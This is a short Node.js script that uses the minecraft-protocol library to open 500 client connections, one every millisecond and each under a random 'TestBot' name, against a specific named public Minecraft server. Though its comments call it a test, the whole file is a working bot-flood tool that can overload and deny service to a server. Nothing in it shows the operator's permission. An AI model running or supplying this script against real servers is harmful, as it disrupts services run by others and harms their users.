const mc = require('minecraft-protocol');

const TARGET_IP = 'play.haidernetwork.fun'; // Change this
const TARGET_PORT = 25565;
const BOT_COUNT = 500; // Adjust for your test
const INTERVAL_MS = 1; // Delay between bot spawns

function createBot(i) {
  try {
    const bot = mc.createClient({
      host: TARGET_IP,
      port: TARGET_PORT,
      username: `TestBot_${Math.random().toString(36).substring(7)}`,
      version: false, // Auto-detect version
    });

    bot.on('error', (err) => {
      console.log(`[Bot ${i}] Error: ${err.message}`);
    });

    bot.on('end', () => {
      console.log(`[Bot ${i}] Disconnected`);
    });
  } catch (e) {
    console.log(`[Bot ${i}] Exception: ${e.message}`);
  }
}

// Launch bots with delay
let count = 0;
const interval = setInterval(() => {
  if (count >= BOT_COUNT) {
    clearInterval(interval);
    return;
  }
  createBot(count);
  count++;
}, INTERVAL_MS);
